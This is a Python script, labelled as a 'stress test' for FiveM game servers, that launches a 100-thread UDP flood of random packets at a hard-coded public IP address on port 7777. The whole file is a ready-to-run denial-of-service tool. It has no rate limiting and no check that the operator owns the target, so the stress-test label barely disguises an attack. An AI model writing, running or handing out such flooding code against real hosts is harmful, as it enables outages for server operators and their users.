import socket
import threading
import random
import os
import time

# --- CONFIGURATION ---
TARGET_IP = "185.169.134.100"  # Replace with your server IP
TARGET_PORT = 7777           # Common port for FiveM/Game servers
THREADS = 100                 # Number of concurrent threads
PACKET_SIZE = 1024            # Size of each UDP packet in bytes
# ---------------------

def generate_payload(size):
    """Generates a random byte string to simulate data."""
    return random._urandom(size)

def udp_flood():
    """Main function for the UDP stress thread."""
    # Create a standard UDP socket
    # AF_INET = IPv4, SOCK_DGRAM = UDP
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    payload = generate_payload(PACKET_SIZE)
    
    while True:
        try:
            # Sending the packet to the target
            sock.sendto(payload, (TARGET_IP, TARGET_PORT))
        except socket.error:
            # If the network buffer is full, wait a microsecond
            time.sleep(0.0001)
        except KeyboardInterrupt:
            break

def start_stress_test():
    print(f"[*] Starting stress test on {TARGET_IP}:{TARGET_PORT}")
    print(f"[*] Launching {THREADS} threads...")

    thread_list = []
    
    for i in range(THREADS):
        t = threading.Thread(target=udp_flood)
        t.daemon = True  # Allows script to exit on Ctrl+C
        thread_list.append(t)
        t.start()

    print("[!] Test is active. Monitor your Firestorm dashboard.")
    
    # Keep the main thread alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Test stopped by user.")

if __name__ == "__main__":
    start_stress_test()